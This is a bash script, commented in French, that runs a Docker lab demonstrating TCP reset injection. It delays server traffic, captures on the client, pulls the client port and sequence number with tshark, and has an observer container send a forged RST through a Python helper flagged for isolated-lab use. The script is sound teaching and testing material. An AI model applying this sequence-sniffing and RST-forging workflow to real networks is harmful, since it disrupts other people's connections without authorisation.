#!/usr/bin/env bash
# scripts/demo_injection.sh
# Usage : ./scripts/demo_injection.sh [expected|wrong]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
cd "$PROJECT_ROOT"

MODE="${1:-expected}"
if [[ "$MODE" != "expected" && "$MODE" != "wrong" ]]; then
  echo "Usage: $0 [expected|wrong]" >&2
  exit 1
fi

DELAY_MS=8000
CAPTURE_SECS=12
CLIENT_CAP="/tmp/forged-reset-${MODE}.pcapng"
LOCAL_CAP="docs/captures/05-forged-reset-${MODE}.pcapng"
CLIENT_LOG="docs/captures/05-forged-reset-${MODE}.client.log"
SERVER_LOG="docs/captures/05-forged-reset-${MODE}.server.log"

mkdir -p docs/captures

NEED_CLEANUP=0
cleanup() {
  if [[ "$NEED_CLEANUP" == "1" ]]; then
    docker compose exec -T server tc qdisc del dev eth0 root 2>/dev/null || true
    docker compose exec -T client pkill -INT tcpdump 2>/dev/null || true
  fi
}
trap cleanup EXIT

echo "[0/5] Répertoire projet : $PROJECT_ROOT"

echo "[1/5] Reset complet du laboratoire (état frais)…"
docker compose down --remove-orphans --timeout 2 >/dev/null 2>&1 || true
docker compose up -d server client observer >/dev/null 2>&1

# Attente : client joignable en exec ET logs montrant un ACK (handshake + échange app OK)
READY=0
for i in $(seq 1 60); do
  if docker compose exec -T client true 2>/dev/null \
     && docker compose logs --tail 10 client 2>/dev/null | grep -q "Received: ACK"; then
    READY=1
    echo "  → Client connecté (ACK confirmé après ${i}s)."
    break
  fi
  sleep 1
done

if [[ "$READY" != "1" ]]; then
  echo "ERREUR : client non connecté après 60s." >&2
  echo "  → Logs client (20 dernières) :" >&2
  docker compose logs --tail 20 client 2>&1 >&2 || true
  echo "  → Logs server (20 dernières) :" >&2
  docker compose logs --tail 20 server 2>&1 >&2 || true
  exit 1
fi

# Sanity check outils (une fois le client confirmé actif)
for tool in tc; do
  if ! docker compose exec -T server sh -c "command -v $tool >/dev/null 2>&1"; then
    echo "ERREUR : '$tool' absent du conteneur server." >&2
    exit 1
  fi
done
for tool in tcpdump tshark; do
  if ! docker compose exec -T client sh -c "command -v $tool >/dev/null 2>&1"; then
    echo "ERREUR : '$tool' absent du conteneur client." >&2
    exit 1
  fi
done

NEED_CLEANUP=1

echo "[2/5] Ajout d'un délai egress serveur (${DELAY_MS} ms)…"
docker compose exec -T server tc qdisc add dev eth0 root netem delay ${DELAY_MS}ms

docker compose exec -T client rm -f "${CLIENT_CAP}"

echo "[3/5] Capture ${CAPTURE_SECS}s sur le CLIENT (voit le RST arriver)…"
docker compose exec -d client tcpdump -U -i eth0 -w "${CLIENT_CAP}" 'tcp port 9000'

sleep 3

RAW="$(docker compose exec -T client tshark \
    -r "${CLIENT_CAP}" \
    -o "tcp.relative_sequence_numbers:FALSE" \
    -T fields \
      -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport \
      -e tcp.flags.syn -e tcp.flags.fin -e tcp.flags.reset \
      -e tcp.ack_raw \
    -E separator=, 2>/dev/null | tr -d '\r')"

OUT="$(echo "$RAW" | awk -F, '
  $1=="10.10.0.10" && $2=="10.10.0.20" && $4=="9000" \
    && $5=="False" && $6=="False" && $7=="False" && $8 != "" { last=$3","$8 }
  END { print last }
')"

PORT="$(echo "$OUT" | cut -d, -f1)"
SEQ="$(echo "$OUT"  | cut -d, -f2)"

if [[ -z "$PORT" || -z "$SEQ" ]]; then
  echo "Échec d'extraction." >&2
  echo "  RAW (5 premières lignes) :" >&2
  echo "$RAW" | head -5 >&2
  exit 2
fi

echo "  → port client = $PORT   seq absolu = $SEQ"

echo "[4/5] Envoi du RST forgé depuis observer (10.10.0.30)…"
docker compose exec -T observer python3 -u src/rst_simulation.py \
  --mode inject \
  --client-port "$PORT" \
  --seq "$SEQ" \
  --sequence-mode "$MODE" \
  --iface eth0 \
  --send --confirm-isolated-lab

REMAINING=$(( CAPTURE_SECS - 4 ))
if [[ $REMAINING -gt 0 ]]; then
  echo "  → attente ${REMAINING}s (RST + ACK retardé)…"
  sleep $REMAINING
fi

docker compose exec -T client pkill -INT tcpdump 2>/dev/null || true
sleep 1

SIZE="$(docker compose exec -T client stat -c '%s' "${CLIENT_CAP}" 2>/dev/null || echo 0)"
echo "  → fichier capture : ${SIZE} bytes"

echo "[5/5] Récupération des preuves…"
# -aq : inclut les containers stoppés (client peut avoir crashé sur expected)
docker cp "$(docker compose ps -aq client):${CLIENT_CAP}" "$LOCAL_CAP"
docker compose logs --no-color client > "$CLIENT_LOG" 2>/dev/null || true
docker compose logs --no-color server > "$SERVER_LOG" 2>/dev/null || true

echo "Capture : $LOCAL_CAP"
echo "Logs    : $CLIENT_LOG / $SERVER_LOG"